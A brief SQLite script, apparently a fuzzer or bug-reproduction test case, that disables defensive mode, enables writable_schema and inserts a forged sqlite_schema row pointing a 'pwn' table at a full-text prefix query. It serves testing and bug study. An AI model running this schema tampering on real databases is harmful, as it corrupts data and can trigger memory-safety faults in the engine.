
.dbconfig defensive off
CREATE VIEW pwn AS SELECT 1 AS z;
PRAGMA writable_schema=ON;
INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('table','pwn','pwn',2,'CREATE TABLE IF NOT EXISTS pwn AS SELECT count(*) AS c FROM ft_prefix WHERE ft_prefix MATCH ''tok*''');
